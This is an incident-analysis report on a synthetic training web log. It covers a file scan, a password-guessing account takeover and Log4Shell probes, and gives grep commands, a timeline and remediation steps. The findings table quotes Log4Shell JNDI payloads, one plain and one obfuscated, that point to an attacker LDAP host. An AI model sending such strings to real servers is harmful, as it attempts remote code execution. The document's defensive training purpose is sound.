# Log Investigation Report: Web Server, 14 November 2026

**Analyst:** Mayu Takahara · **Data:** practice web server log generated with [`gen_log.py`](gen_log.py)

## Summary

Between 09:00 and 12:00 (JST) on 14 November 2026, the web server log shows three separate attacks among normal customer traffic. **The most serious: an attacker guessed a customer's password after 40 failed tries, logged in at 10:40, and viewed that customer's account and order history.** Earlier, at 10:02, an automated tool searched for sensitive files such as passwords and backups, but none of them were exposed. At 11:12, someone sent an attack aimed at a known Java vulnerability (Log4Shell); the log cannot show whether it worked, so this needs to be checked on the server.

## Scope and data

| Item | Value |
|---|---|
| File | `access.log` (combined log format) |
| Lines | 425 |
| Time range | 14/Nov/2026 09:00:57 to 11:59:25 (+0900, JST) |
| How it was produced | `python3 gen_log.py` (fixed random seed 7, so anyone gets the identical log) |
| Addresses | Documentation ranges only (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) |

## Method

All commands were run in Kali Linux on `access.log`. Results are shown after each command.

```bash
# 1. Size and format
wc -l access.log                                   # 425
head -3 access.log

# 2. Time range
head -1 access.log | cut -d' ' -f4                 # [14/Nov/2026:09:00:57
tail -1 access.log | cut -d' ' -f4                 # [14/Nov/2026:11:59:25

# 3. Overview: requests per IP, status code, hour and method
awk '{print $1}' access.log | sort | uniq -c | sort -nr
#   60 192.0.2.66 · 59/56/55/55/51/44 198.51.100.x (six IPs) · 43 203.0.113.77 · 2 203.0.113.200
awk '{print $9}' access.log | sort | uniq -c | sort -nr
#   306 200 · 54 404 · 40 401 · 24 304 · 1 302
cut -d: -f2 access.log | sort | uniq -c
#   111 (09:00) · 202 (10:00) · 112 (11:00)
awk '{print $6}' access.log | sort | uniq -c
#   384 GET · 41 POST

# 4. Finding 1: the scanner
grep -c '^192.0.2.66 ' access.log                                       # 60
grep '^192.0.2.66 ' access.log | head -1 | cut -d' ' -f4                # [14/Nov/2026:10:02:00
grep '^192.0.2.66 ' access.log | tail -1 | cut -d' ' -f4                # [14/Nov/2026:10:03:58
grep '^192.0.2.66 ' access.log | awk '{print $7}' | sort -u             # 10 distinct paths
grep '^192.0.2.66 ' access.log | awk '{print $9}' | sort | uniq -c      # 54 x 404, 6 x 200
grep ' 404 ' access.log | awk '{print $1}' | sort | uniq -c             # 54 192.0.2.66 (all 404s)

# 5. Finding 2: password guessing
grep '"POST /login' access.log | awk '{print $1, $9}' | sort | uniq -c
#   40 203.0.113.77 401 · 1 203.0.113.77 302
grep '^203.0.113.77 ' access.log | head -1 | cut -d' ' -f4              # [14/Nov/2026:10:30:00
grep '^203.0.113.77 ' access.log | tail -4

# 6. Finding 3: Log4Shell probes
grep -c 'jndi' access.log                                               # 1  (misses the obfuscated line)
grep -F -c '${' access.log                                              # 2
grep -F -n '${' access.log                                              # lines 338 and 339
```

**Searches that found less than expected:** `grep -c 'jndi'` found only **1** of the 2 Log4Shell attempts. The second one is obfuscated (`${${lower:j}ndi:...}`), so the word "jndi" never appears in one piece. Searching for the structure `${` found both.

## Findings

| # | Time (JST) | Source | Activity | Evidence | ATT&CK | Confidence |
|---|---|---|---|---|---|---|
| 1 | 10:02:00–10:03:58 | 192.0.2.66 | Automated scan for sensitive files (`.env`, `.git/config`, `.aws/credentials`, `/backup.zip`, admin pages) | 60 requests in under 2 minutes, one every 2 s; 10 paths × 6 rounds; all 54 of the log's 404s; User-Agent `LabScanner/1.0`; only `/robots.txt` returned 200 | Active Scanning: Wordlist Scanning, T1595.003 | **High** that it was a scan. No evidence that any sensitive file was exposed. |
| 2 | 10:30:00–10:40:31 | 203.0.113.77 | Password guessing on the login form, then **successful login** and access to account and order pages | 40 × `POST /login` → 401, every 15 s; `POST /login` → 302 at 10:40:15; `/account` → 200 at 10:40:20; `/account/orders` → 200 at 10:40:31 | Brute Force: Password Guessing, T1110.001; then Valid Accounts, T1078 | **High** that an account was taken over and its order history viewed. **Unknown** which account. |
| 3 | 11:12:00–11:12:05 | 203.0.113.200 | Log4Shell probes hidden in the User-Agent, one plain and one obfuscated | User-Agents `${jndi:ldap://203.0.113.200:1389/a}` and `${${lower:j}ndi:ldap://...}`; both requests for `/` returned 200 | Exploit Public-Facing Application, T1190 | **High** that an attack was attempted. **Unknown** whether it succeeded: the 200 only means the home page was served. |

**Inference:** the 10:00 hour has 202 requests, about twice the other hours. Removing the scan (60) and the password attack (43) leaves 99, close to the other hours, so the extra traffic in that hour was almost entirely attack traffic.

## Timeline (JST, 14 November 2026)

| Time | Event |
|---|---|
| 09:00:57 | First log entry; normal customer traffic from six 198.51.100.x addresses throughout the morning |
| 10:02:00 | Scanner 192.0.2.66 starts requesting sensitive files |
| 10:03:58 | Scan ends (60 requests; only `/robots.txt` found) |
| 10:30:00 | 203.0.113.77 starts failing logins (401) every 15 seconds |
| 10:39:45 | 40th failed login |
| **10:40:15** | **Login succeeds (302)** |
| 10:40:20 | Attacker opens `/account` |
| 10:40:31 | Attacker opens `/account/orders` |
| 11:12:00 | 203.0.113.200 sends a Log4Shell probe in the User-Agent |
| 11:12:05 | Same source sends an obfuscated Log4Shell probe |
| 11:59:25 | Last log entry |

## Recommendations

1. **Contain the account takeover (Finding 2). Do this now.** Use the application's own logs for 10:40:15 to identify the account. Reset its password, end all its sessions, and tell the customer. Check whether exposure of their order history must be reported under Japan's personal information law (APPI).
2. **Protect the login form (Finding 2).** Lock or slow down logins after several failures, alert on runs of 401s from one IP, and offer two-factor authentication.
3. **Confirm whether Log4Shell worked (Finding 3).** Check whether the server uses Log4j and which version; upgrade it if it is vulnerable. Check firewall or network logs for any outbound connection to 203.0.113.200 on port 1389 around 11:12.

Finding 1 needs no urgent action because nothing was exposed, but sensitive files (`.env`, backups, keys) should never be stored in the web folder.

## Limitations

- **The access log does not record usernames or passwords**, so it cannot show which account was taken over. The application's own logs are needed.
- **The log cannot show whether the Log4Shell attempt executed.** That happens inside the server after the page is sent, so it needs network logs or a check of the server itself.
- The data covers **one web server for three hours**. The attackers may have done more elsewhere or at other times.
- IP addresses identify the source of the traffic, not the person behind it. Attackers often use proxies or other people's machines.
- This is a **synthetic practice log** made for training, not data from a real incident.
